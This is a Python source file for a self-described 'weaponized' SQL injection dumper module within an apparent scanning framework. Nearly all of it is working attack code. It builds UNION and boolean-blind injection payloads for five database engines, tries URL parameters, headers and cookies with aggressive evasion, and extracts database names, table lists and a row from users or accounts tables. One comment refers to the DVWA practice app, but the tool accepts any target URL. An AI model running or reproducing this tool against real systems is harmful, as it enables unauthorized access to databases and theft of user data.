"""TànPhá V8.1 — Weaponized SQLi Dumper (Marker ColCount + Hex Sep + GET Submit)."""

import html
import random
import time
from urllib.parse import urlparse, parse_qsl, urlencode, urlunparse

from modules.base import BaseModule
from core.context import TargetContext, Evidence, Finding
from core.verification import VerificationResult, VerificationStatus
from core.evasion_engine import EvasionEngine
from network.config import EvasionLevel


# ============================================================
# Payload Builders
# ============================================================
class PayloadBuilder:
    name = "base"
    needs_dual = False
    def length_sql(self, sub): raise NotImplementedError
    def char_sql(self, sub, pos): raise NotImplementedError
    def db_sql(self): raise NotImplementedError
    def user_sql(self): raise NotImplementedError
    def version_sql(self): raise NotImplementedError
    def tables_agg_sql(self): raise NotImplementedError
    def columns_agg_sql(self, table): raise NotImplementedError
    def cell_sql(self, table, column, row_idx): raise NotImplementedError
    def comment(self): return "-- -"


class MySQLBuilder(PayloadBuilder):
    name = "mysql"
    def length_sql(self, sub): return f"LENGTH(({sub}))"
    def char_sql(self, sub, pos): return f"ASCII(SUBSTRING(({sub}),{pos},1))"
    def db_sql(self): return "database()"
    def user_sql(self): return "user()"
    def version_sql(self): return "version()"
    # Hex separator 0x7c7c7c = "|||" (no quote, safe from parser)
    def tables_agg_sql(self):
        return "(SELECT group_concat(table_name SEPARATOR 0x7c7c7c) FROM information_schema.tables WHERE table_schema=database())"
    def columns_agg_sql(self, table):
        return f"(SELECT group_concat(column_name SEPARATOR 0x7c7c7c) FROM information_schema.columns WHERE table_schema=database() AND table_name='{table}')"
    def cell_sql(self, table, column, row_idx):
        return f"(SELECT `{column}` FROM `{table}` LIMIT 1 OFFSET {row_idx})"
    def comment(self): return "#"


class PostgreSQLBuilder(PayloadBuilder):
    name = "postgresql"
    def length_sql(self, sub): return f"LENGTH(CAST(({sub}) AS TEXT))"
    def char_sql(self, sub, pos): return f"ASCII(SUBSTRING(CAST(({sub}) AS TEXT),{pos},1))"
    def db_sql(self): return "current_database()"
    def user_sql(self): return "current_user"
    def version_sql(self): return "version()"
    def tables_agg_sql(self):
        return "(SELECT string_agg(table_name::text, '|||') FROM information_schema.tables WHERE table_schema='public')"
    def columns_agg_sql(self, table):
        return f"(SELECT string_agg(column_name::text, '|||') FROM information_schema.columns WHERE table_schema='public' AND table_name='{table}')"
    def cell_sql(self, table, column, row_idx):
        return f"(SELECT CAST(\"{column}\" AS TEXT) FROM \"{table}\" LIMIT 1 OFFSET {row_idx})"
    def comment(self): return "-- -"


class MSSQLBuilder(PayloadBuilder):
    name = "mssql"
    def length_sql(self, sub): return f"LEN(CAST(({sub}) AS NVARCHAR(MAX)))"
    def char_sql(self, sub, pos): return f"ASCII(SUBSTRING(CAST(({sub}) AS NVARCHAR(MAX)),{pos},1))"
    def db_sql(self): return "DB_NAME()"
    def user_sql(self): return "SYSTEM_USER"
    def version_sql(self): return "@@version"
    def tables_agg_sql(self):
        return "(SELECT STRING_AGG(name, '|||') FROM sys.tables)"
    def columns_agg_sql(self, table):
        return f"(SELECT STRING_AGG(c.name, '|||') FROM sys.columns c JOIN sys.tables t ON c.object_id=t.object_id WHERE t.name='{table}')"
    def cell_sql(self, table, column, row_idx):
        return f"(SELECT CAST([{column}] AS NVARCHAR(MAX)) FROM [{table}] ORDER BY (SELECT NULL) OFFSET {row_idx} ROWS FETCH NEXT 1 ROWS ONLY)"
    def comment(self): return "-- -"


class SQLiteBuilder(PayloadBuilder):
    name = "sqlite"
    def length_sql(self, sub): return f"LENGTH(({sub}))"
    def char_sql(self, sub, pos): return f"UNICODE(SUBSTR(({sub}),{pos},1))"
    def db_sql(self): return "'main'"
    def user_sql(self): return "'sqlite'"
    def version_sql(self): return "sqlite_version()"
    def tables_agg_sql(self):
        return "(SELECT group_concat(name, '|||') FROM sqlite_master WHERE type='table')"
    def columns_agg_sql(self, table):
        return f"(SELECT group_concat(name, '|||') FROM pragma_table_info('{table}'))"
    def cell_sql(self, table, column, row_idx):
        return f"(SELECT \"{column}\" FROM \"{table}\" LIMIT 1 OFFSET {row_idx})"
    def comment(self): return "-- -"


class OracleBuilder(PayloadBuilder):
    name = "oracle"
    needs_dual = True
    def length_sql(self, sub): return f"LENGTH({sub})"
    def char_sql(self, sub, pos): return f"ASCII(SUBSTR({sub}, {pos}, 1))"
    def db_sql(self): return "SYS_CONTEXT('USERENV', 'DB_NAME')"
    def user_sql(self): return "USER"
    def version_sql(self): return "(SELECT banner FROM v$version WHERE ROWNUM=1)"
    def tables_agg_sql(self):
        return "(SELECT LISTAGG(table_name, '|||') WITHIN GROUP (ORDER BY table_name) FROM user_tables)"
    def columns_agg_sql(self, table):
        return f"(SELECT LISTAGG(column_name, '|||') WITHIN GROUP (ORDER BY column_name) FROM user_tab_columns WHERE table_name='{table.upper()}')"
    def cell_sql(self, table, column, row_idx):
        if row_idx == 0:
            return f"(SELECT {column} FROM {table} WHERE ROWNUM=1)"
        return f"(SELECT {column} FROM (SELECT {column}, ROWNUM AS rn FROM {table}) WHERE rn={row_idx+1})"
    def comment(self): return "-- -"


BUILDERS = {"mysql": MySQLBuilder(), "postgresql": PostgreSQLBuilder(),
            "mssql": MSSQLBuilder(), "sqlite": SQLiteBuilder(), "oracle": OracleBuilder()}
FALLBACK_ORDER = ["postgresql", "mysql", "oracle", "mssql", "sqlite"]
FAST_DIALECTS = ["postgresql", "mysql"]


# ============================================================
# Core Dumper
# ============================================================
class SQLiDumper:
    PREFIXES = ["'", "')", "-1"]
    UNION_VARIANTS = ["UNION SELECT", "UNION ALL SELECT", "UNION DISTINCT SELECT"]
    MAX_DB_LEN = 40
    MAX_USER_LEN = 40
    MAX_TABLES_AGG_LEN = 200
    MAX_COLS_AGG_LEN = 200
    MAX_CELL_LEN = 60
    MAX_TABLES = 10
    MAX_COLUMNS = 10

    def __init__(self, http_client, auth_checker, base_url, param,
                 method="GET", timeout=20, dbms_hint=None, vector="param",
                 all_params=None):
        self.http = http_client
        self.auth = auth_checker
        self.base_url = base_url
        self.param = param
        self.method = method.upper()
        self.vector = vector
        self.timeout = timeout
        self.dbms = dbms_hint
        self.builder = None
        self.prefix = "'"
        self.true_len = 0
        self.false_len = 0
        self.request_count = 0
        self.all_params = list(all_params or [])
        self.evasion = EvasionEngine(level=EvasionLevel.AGGRESSIVE, db_type="mysql")

    def _post_url(self):
        p = urlparse(self.base_url)
        return urlunparse((p.scheme, p.netloc, p.path, "", "", ""))

    def _build_form_data(self, payload):
        """Build POST form — payload + Submit + extra discovered params."""
        data = {self.param: payload}
        for extra in self.all_params:
            if extra == self.param:
                continue
            if extra.lower() in ("submit", "button", "answer"):
                data[extra] = "Submit"
            elif extra.lower() in ("csrf", "token"):
                continue
            else:
                data[extra] = "1"
        if "Submit" not in data and any(
                k.lower() in ("submit", "button", "answer")
                for k in self.all_params):
            data["Submit"] = "Submit"
        return data

    def _get_url(self, payload):
        """GET URL — payload + Submit + extra params from discovery."""
        p = urlparse(self.base_url)
        q = dict(parse_qsl(p.query, keep_blank_values=True))
        q[self.param] = payload
        for extra in self.all_params:
            if extra == self.param:
                continue
            if extra in q:
                continue
            if extra.lower() in ("submit", "button", "answer"):
                q[extra] = "Submit"
            elif extra.lower() in ("csrf", "token"):
                continue
            else:
                q[extra] = "1"
        return urlunparse((p.scheme, p.netloc, p.path, p.params,
                           urlencode(q, safe=""), p.fragment))

    def _send(self, payload):
        if self.http is None:
            return None
        self.request_count += 1
        try:
            if self.vector == "header":
                headers = {self.param: payload}
                if self.param.lower() != "referer":
                    headers["Referer"] = self.base_url
                res = self.http.request("GET", self.base_url, headers=headers,
                                        auth_checker=self.auth, bypass_mutation=True,
                                        timeout=self.timeout)
            elif self.vector == "cookie":
                headers = {"Cookie": f"{self.param}={payload}",
                           "Referer": self.base_url}
                res = self.http.request("GET", self.base_url, headers=headers,
                                        auth_checker=self.auth, bypass_mutation=True,
                                        timeout=self.timeout)
            else:
                if self.method == "POST":
                    data = self._build_form_data(payload)
                    res = self.http.request("POST", self._post_url(),
                                            data=data,
                                            headers={"Referer": self.base_url},
                                            auth_checker=self.auth, bypass_mutation=True,
                                            timeout=self.timeout)
                else:
                    res = self.http.request("GET", self._get_url(payload),
                                            target_param=self.param, auth_checker=self.auth,
                                            bypass_mutation=True, timeout=self.timeout)
            return res.response if res and res.response is not None else None
        except Exception as e:
            print(f"  [!] send error: {e.__class__.__name__}")
            return None

    # ============ UNION ATTACK ============
    def _find_column_count(self, builder):
        """Marker-based column count (reliable, not length-based)."""
        marker = "MD" + str(random.randint(10000, 99999))
        dual = " FROM dual" if builder.needs_dual else ""
        for n in range(1, 11):
            cols = ["NULL"] * n
            cols[0] = f"'{marker}'"
            payload = f"{self.prefix} UNION SELECT {','.join(cols)}{dual} {builder.comment()}"
            r = self._send(payload)
            if r is None:
                continue
            if r.status_code >= 400:
                continue
            body = html.unescape(r.text or "")
            if marker in body:
                lower = body.lower()
                if ("syntax error" in lower or "have an error" in lower
                        or "invalid query" in lower or "error in your sql" in lower):
                    continue
                return n
        return 0

    def _test_union_execution(self, builder, variant, col_count, col_pos):
        ms = "TS" + str(random.randint(1000, 9999))
        me = "TE"
        if builder.name == "mysql":
            wrapped = f"concat('{ms}', '1', '{me}')"
        elif builder.name == "mssql":
            wrapped = f"('{ms}' + '1' + '{me}')"
        else:
            wrapped = f"('{ms}' || '1' || '{me}')"
        cols = ["NULL"] * col_count
        cols[col_pos] = wrapped
        dual = " FROM dual" if builder.needs_dual else ""
        payload = f"{self.prefix} {variant} {','.join(cols)}{dual} {builder.comment()}"
        r = self._send(payload)
        if r is not None and r.status_code < 400:
            body = html.unescape(r.text or "")
            if f"{ms}1{me}" in body:
                return True
        return False

    def _try_union(self, builder):
        col_count = self._find_column_count(builder)
        if col_count == 0:
            print(f"    [-] Column count detection failed")
            return None, 0, -1
        print(f"    [+] Column count: {col_count}")
        for variant in self.UNION_VARIANTS:
            for pos in range(col_count):
                if self._test_union_execution(builder, variant, col_count, pos):
                    print(f"    [+] UNION works: {variant!r} at col {pos}/{col_count}")
                    return variant, col_count, pos
        return None, 0, -1

    def _union_extract(self, builder, expr, variant, col_count, col_pos):
        ms = "MS" + str(int(time.time() * 1000))[-6:]
        me = "ME"
        if builder.name == "postgresql":
            wrapped = f"('{ms}' || COALESCE(CAST(({expr}) AS TEXT), 'NULL') || '{me}')"
        elif builder.name == "mysql":
            wrapped = f"concat('{ms}', COALESCE(CAST(({expr}) AS CHAR), 'NULL'), '{me}')"
        elif builder.name == "mssql":
            wrapped = f"('{ms}' + COALESCE(CAST(({expr}) AS NVARCHAR(MAX)), 'NULL') + '{me}')"
        elif builder.name == "oracle":
            wrapped = f"('{ms}' || COALESCE(TO_CHAR(({expr})), 'NULL') || '{me}')"
        else:
            wrapped = f"('{ms}' || COALESCE(CAST(({expr}) AS TEXT), 'NULL') || '{me}')"
        cols = ["NULL"] * col_count
        cols[col_pos] = wrapped
        dual = " FROM dual" if builder.needs_dual else ""
        payload = f"{self.prefix} {variant} {','.join(cols)}{dual} {builder.comment()}"
        r = self._send(payload)
        if r is None:
            return None
        body = html.unescape(r.text or "")
        # FIX v8.2: DVWA echoes payload in "ID:" field before result.
        # Use rfind — real result is the LAST occurrence.
        i = body.rfind(ms)
        if i < 0:
            return None
        j = body.find(me, i + len(ms))
        if j < 0:
            return None
        result = body[i + len(ms):j]
        if expr in result:
            return None
        # FIX v8.2: space-delimited guard (||| separator passes, || operator rejected)
        for kw in ("COALESCE", "CAST(", "TO_CHAR", "concat(", "concat_ws(",
                   " || ", " FROM ", "SELECT ", "UNION "):
            if kw in result:
                return None
        if "ORA-" in result:
            return None
        return result

    def _dump_union(self, builder, variant, col_count, text_col):
        print(f"    [*] Extracting via UNION")
        info = {}
        v = self._union_extract(builder, builder.db_sql(), variant, col_count, text_col)
        if v and v != "NULL":
            info["db"] = v
            print(f"    [+] db: {v!r}")
        v = self._union_extract(builder, builder.user_sql(), variant, col_count, text_col)
        if v and v != "NULL":
            info["user"] = v
            print(f"    [+] user: {v!r}")
        try:
            v = self._union_extract(builder, builder.version_sql(), variant, col_count, text_col)
            if v and v != "NULL":
                info["version"] = v
                print(f"    [+] version: {v!r}")
        except Exception:
            pass
        v = self._union_extract(builder, builder.tables_agg_sql(), variant, col_count, text_col)
        if v and v != "NULL":
            tables = [t for t in v.split("|||") if t][:self.MAX_TABLES]
            info["tables"] = tables
            print(f"    [+] tables: {tables}")
            target = next((t for t in tables if t.lower().startswith(
                ("users", "user", "accounts", "members"))),
                tables[0] if tables else None)
            if target:
                v = self._union_extract(builder, builder.columns_agg_sql(target),
                                        variant, col_count, text_col)
                if v and v != "NULL":
                    cols = [c for c in v.split("|||") if c][:self.MAX_COLUMNS]
                    info[f"columns_{target}"] = cols
                    print(f"    [+] {target}.columns: {cols}")
                    if cols:
                        row = {}
                        for col in cols[:3]:
                            v = self._union_extract(
                                builder, builder.cell_sql(target, col, 0),
                                variant, col_count, text_col)
                            if v and v != "NULL":
                                row[col] = v
                                print(f"    [+] {col} = {v!r}")
                        if row:
                            info[f"row_{target}_0"] = row
        return info

    # ============ BOOLEAN FALLBACK ============
    def _capture_baseline(self, builder):
        ts, fs = [], []
        for i in range(3):
            r_t = self._send(f"{self.prefix} OR 1=1 {builder.comment()}")
            r_f = self._send(f"{self.prefix} OR 1=2 {builder.comment()}")
            if r_t is None or r_f is None:
                if i == 2:
                    return False
                continue
            if r_t.status_code >= 400 or r_f.status_code >= 400:
                if i == 2:
                    return False
                continue
            ts.append(len(r_t.text))
            fs.append(len(r_f.text))
        if not ts or not fs:
            return False
        self.true_len = sum(ts) // len(ts)
        self.false_len = sum(fs) // len(fs)
        gap = abs(self.true_len - self.false_len)
        max_len = max(self.true_len, self.false_len)
        if gap < 100:
            print(f"    [*] gap={gap} too small (T={self.true_len}, F={self.false_len})")
            if gap < 20:
                print(f"    [!] Responses almost identical — check Submit/auth")
            return False
        if max_len > 0 and gap / max_len < 0.03:
            print(f"    [*] gap ratio={gap / max_len:.3f} too small")
            return False
        for s in ts:
            if abs(s - self.true_len) > self.true_len * 0.05:
                return False
        for s in fs:
            if abs(s - self.false_len) > self.false_len * 0.05:
                return False
        return True

    def _is_true(self, r):
        if r is None or r.status_code >= 400:
            return None
        actual = len(r.text)
        gap = abs(self.true_len - self.false_len)
        if gap < 100:
            return None
        dt, df = abs(actual - self.true_len), abs(actual - self.false_len)
        if dt > gap * 0.55 and df > gap * 0.55:
            return None
        return dt < df

    def _bool_test(self, expr, builder):
        payload = f"{self.prefix} OR ({expr}) {builder.comment()}"
        for attempt in range(2):
            r = self._send(payload)
            if r is None or r.status_code >= 400:
                if attempt == 0:
                    time.sleep(0.5)
                    continue
                return None
            return self._is_true(r)
        return None

    def _extract_int(self, sub, builder, max_val=10000):
        low, high = 0, max_val
        while low < high:
            mid = (low + high + 1) // 2
            res = self._bool_test(f"({sub})>={mid}", builder)
            if res is True:
                low = mid
            elif res is False:
                high = mid - 1
            else:
                return None
        return low

    def _extract_char(self, sub, pos, builder):
        low, high = 32, 126
        while low < high:
            mid = (low + high) // 2
            res = self._bool_test(f"{builder.char_sql(sub, pos)}>{mid}", builder)
            if res is True:
                low = mid + 1
            elif res is False:
                high = mid
            else:
                return None
        return chr(low) if 32 <= low <= 126 else ""

    def _extract_string(self, sub, builder, max_len=100, label="", allow_partial=False):
        length = self._extract_int(builder.length_sql(sub), builder, max_len)
        if length is None or length <= 0 or length > max_len:
            print(f"    [-] {label}: length={length}")
            return ""
        print(f"    [*] {label}: len={length}")
        res = ""
        for pos in range(1, length + 1):
            c = self._extract_char(sub, pos, builder)
            if c is None:
                time.sleep(0.5)
                c = self._extract_char(sub, pos, builder)
            if c is None:
                if allow_partial:
                    return res
                return ""
            if not c:
                if pos == length:
                    break
                if allow_partial:
                    return res
                return ""
            res += c
            if pos % 10 == 0 or pos == length:
                print(f"        [{pos}/{length}] {res!r}")
        return res

    def _dump_boolean(self, builder):
        info = {}
        print(f"    [*] extracting db...")
        db = self._extract_string(builder.db_sql(), builder, self.MAX_DB_LEN, "db")
        if db:
            info["db"] = db
            print(f"    [+] db: {db!r}")
        print(f"    [*] extracting user...")
        user = self._extract_string(builder.user_sql(), builder, self.MAX_USER_LEN, "user")
        if user:
            info["user"] = user
            print(f"    [+] user: {user!r}")
        print(f"    [*] enumerating tables...")
        ta = self._extract_string(builder.tables_agg_sql(), builder,
                                  self.MAX_TABLES_AGG_LEN, "tables")
        if ta:
            tables = [t for t in ta.split("|||") if t][:self.MAX_TABLES]
            info["tables"] = tables
            print(f"    [+] tables: {tables}")
            target = next((t for t in tables if t.lower().startswith(
                ("users", "user", "accounts"))),
                tables[0] if tables else None)
            if target:
                ca = self._extract_string(builder.columns_agg_sql(target), builder,
                                          self.MAX_COLS_AGG_LEN, f"{target}.columns")
                if ca:
                    cols = [c for c in ca.split("|||") if c][:self.MAX_COLUMNS]
                    info[f"columns_{target}"] = cols
                    print(f"    [+] {target}.columns: {cols}")
                    if cols:
                        row = {}
                        for col in cols[:3]:
                            val = self._extract_string(
                                builder.cell_sql(target, col, 0), builder,
                                self.MAX_CELL_LEN, f"{target}.{col}[0]",
                                allow_partial=True)
                            if val:
                                row[col] = val
                                print(f"    [+] {col} = {val!r}")
                        if row:
                            info[f"row_{target}_0"] = row
        return info

    # ============ ORCHESTRATOR ============
    def try_dialect(self, builder_name, prefix, union_mode=True):
        builder = BUILDERS[builder_name]
        self.prefix = prefix
        self.evasion.db_type = builder_name
        print(f"[*] Try {builder_name} (prefix={prefix!r})")
        if union_mode:
            variant, col_count, text_col = self._try_union(builder)
            if variant:
                info = self._dump_union(builder, variant, col_count, text_col)
                if info:
                    self.builder = builder
                    self.dbms = builder_name
                    return self._package(builder, info, "UNION_FAST")
                print(f"    [!] UNION worked but dump failed, falling back")
        if not self._capture_baseline(builder):
            print(f"[-] {builder_name}: boolean oracle failed")
            return None
        print(f"[+] {builder_name}: CONFIRMED (T={self.true_len}, F={self.false_len})")
        self.builder = builder
        self.dbms = builder_name
        info = self._dump_boolean(builder)
        if not info:
            return None
        return self._package(builder, info, "BOOLEAN_BLIND")

    def _package(self, builder, info, technique):
        print(f"\n[*] Total requests: {self.request_count}")
        print(f"[*] Technique: {technique}")
        summary = ", ".join(
            f"{k}={v}" for k, v in info.items() if not isinstance(v, (list, dict)))
        text = f"SQLi confirmed via {self.method} param={self.param} ({technique}). Extracted: {summary}"
        if "tables" in info:
            text += f" tables={info['tables']}"
        return {"dbms": builder.name, "method": self.method, "param": self.param,
                "info": info, "tables": info.get("tables", []), "target": None,
                "columns": [], "data": [], "evidence_text": text,
                "technique": technique}

    def run(self):
        for prefix in self.PREFIXES:
            for name in FALLBACK_ORDER:
                result = self.try_dialect(name, prefix, union_mode=True)
                if result:
                    return result
        return None

    def run_fast(self):
        for name in FAST_DIALECTS:
            result = self.try_dialect(name, "'", union_mode=False)
            if result:
                return result
        return None


# ============================================================
# Framework Adapter
# ============================================================
class SQLiDumperModule(BaseModule):
    name = "SQLiDumper"
    module_id = "sqli_dump"
    version = "8.2 (rfind fix + space-safe guard)"
    vulnerability_class = "SQL_INJECTION"
    default_impact = "DATABASE_ACCESS"
    default_privilege = "LIMITED"

    COMMON_PARAMS = ["id", "user_id", "uid", "user", "cat", "category",
                     "article", "post", "page", "q"]
    NON_INJECTABLE = ("csrf", "token", "submit", "answer", "button", "s")
    MAX_TRIES = 3

    COMMON_HEADERS = [
        "X-Forwarded-For", "X-Real-IP", "X-Client-IP",
        "User-Agent", "Referer", "X-Original-URL", "X-Rewrite-URL",
    ]
    COMMON_COOKIES = ["session", "PHPSESSID", "token", "user", "id", "sid"]

    def _param_candidates(self, context):
        discovered = [p for p in (context.discovery.parameters or [])
                      if p and p.lower() not in self.NON_INJECTABLE]
        ordered = discovered[:]
        for p in self.COMMON_PARAMS:
            if p not in ordered:
                ordered.append(p)
        return ordered

    def _methods(self, context):
        first = (getattr(context.discovery, "form_method", "") or "GET").upper()
        if first not in ("GET", "POST"):
            first = "GET"
        return [first, "POST" if first == "GET" else "GET"]

    def _dumper(self, context, method, param, checker, dbms_hint=None):
        return SQLiDumper(
            http_client=context.http_client, auth_checker=checker,
            base_url=context.target.base_url, param=param,
            method=method, dbms_hint=dbms_hint,
            all_params=list(context.discovery.parameters or []),
        )

    def can_run(self, context):
        return bool(context.target.base_url)

    def assess(self, context, scope_checker=None):
        print("=== TànPhá SQLi Dumper v8.1 ===")
        params = self._param_candidates(context)
        methods = self._methods(context)

        tries = 0
        for method in methods:
            for param in params:
                if tries >= self.MAX_TRIES:
                    break
                tries += 1
                d = self._dumper(context, method, param, scope_checker)
                print(f"  --> try {method} param={param!r}")
                result = d.run()
                if not result:
                    continue
                text = result["evidence_text"]
                print(f"[*] Total requests: {d.request_count}")
                return [Evidence(
                    attempt_id="sqli_dump_param", module_id=self.module_id,
                    module_version=self.version, location=context.target.base_url,
                    parameter=param, outcome="DUMP_SUCCESS",
                    reason_code=result["technique"] + "_SQLI", reason_detail=text,
                    confidence=0.95, evidence_text=text,
                    assess_payload=f"vector=param;method={method};name={param};dbms={result['dbms']}",
                    baseline_reference=f"{method}:{param}:{result['dbms']}:{d.prefix}",
                )]

        print("[*] Phase 2: Header injection...")
        for header in self.COMMON_HEADERS:
            print(f"  --> try header {header!r}")
            d = self._dumper(context, "GET", header, scope_checker)
            d.vector = "header"
            result = d.run_fast()
            if not result:
                continue
            text = result["evidence_text"]
            print(f"[*] Total requests: {d.request_count}")
            return [Evidence(
                attempt_id="sqli_dump_header", module_id=self.module_id,
                module_version=self.version, location=context.target.base_url,
                parameter=f"header:{header}", outcome="DUMP_SUCCESS",
                reason_code=result["technique"] + "_SQLI", reason_detail=text,
                confidence=0.90, evidence_text=text,
                assess_payload=f"vector=header;name={header};dbms={result['dbms']}",
                baseline_reference=f"HEADER:{header}:{result['dbms']}:{d.prefix}",
            )]

        print("[*] Phase 3: Cookie injection...")
        for cookie in self.COMMON_COOKIES:
            print(f"  --> try cookie {cookie!r}")
            d = self._dumper(context, "GET", cookie, scope_checker)
            d.vector = "cookie"
            result = d.run_fast()
            if not result:
                continue
            text = result["evidence_text"]
            print(f"[*] Total requests: {d.request_count}")
            return [Evidence(
                attempt_id="sqli_dump_cookie", module_id=self.module_id,
                module_version=self.version, location=context.target.base_url,
                parameter=f"cookie:{cookie}", outcome="DUMP_SUCCESS",
                reason_code=result["technique"] + "_SQLI", reason_detail=text,
                confidence=0.90, evidence_text=text,
                assess_payload=f"vector=cookie;name={cookie};dbms={result['dbms']}",
                baseline_reference=f"COOKIE:{cookie}:{result['dbms']}:{d.prefix}",
            )]

        print("[-] sqli_dump: all combinations failed.")
        return []

    def verify(self, context, evidence, scope_checker=None):
        ref = evidence.baseline_reference or ""
        parts = ref.split(":")
        if len(parts) < 4:
            return VerificationResult(
                status=VerificationStatus.REJECTED, confidence=0.0,
                reason_code="INVALID_REF", reason_detail="Missing baseline reference",
                verify_payload="",
            )
        first = parts[0]
        if first == "HEADER":
            vector = "header"; method = "GET"; param = parts[1]
        elif first == "COOKIE":
            vector = "cookie"; method = "GET"; param = parts[1]
        else:
            vector = "param"; method = first; param = parts[1]
        dbms = parts[2] if len(parts) > 2 else None
        prefix = parts[3] if len(parts) > 3 else "'"
        d = self._dumper(context, method, param, scope_checker, dbms_hint=dbms)
        d.vector = vector
        d.prefix = prefix
        result = d.run() if vector == "param" else d.run_fast()
        if result:
            return VerificationResult(
                status=VerificationStatus.VALIDATED, confidence=0.90,
                reason_code="SQLI_CONFIRMED",
                reason_detail=f"Re-verified on {vector}={param}",
                verify_payload=f"vector={vector};name={param};dbms={dbms}",
            )
        return VerificationResult(
            status=VerificationStatus.REJECTED, confidence=0.0,
            reason_code="VERIFY_FAILED",
            reason_detail=f"Re-test failed on {vector}={param}",
            verify_payload="",
        )

    def exploit(self, context, finding):
        ref = finding.baseline_reference if hasattr(finding, "baseline_reference") else ""
        parts = (ref or "").split(":")
        if len(parts) < 4:
            return []
        first = parts[0]
        if first == "HEADER":
            vector = "header"; method = "GET"; param = parts[1]
        elif first == "COOKIE":
            vector = "cookie"; method = "GET"; param = parts[1]
        else:
            vector = "param"; method = first; param = parts[1]
        dbms = parts[2] if len(parts) > 2 else None
        prefix = parts[3] if len(parts) > 3 else "'"
        d = self._dumper(context, method, param, None, dbms_hint=dbms)
        d.vector = vector
        d.prefix = prefix
        result = d.run() if vector == "param" else d.run_fast()
        if result:
            return result["info"]
        return []
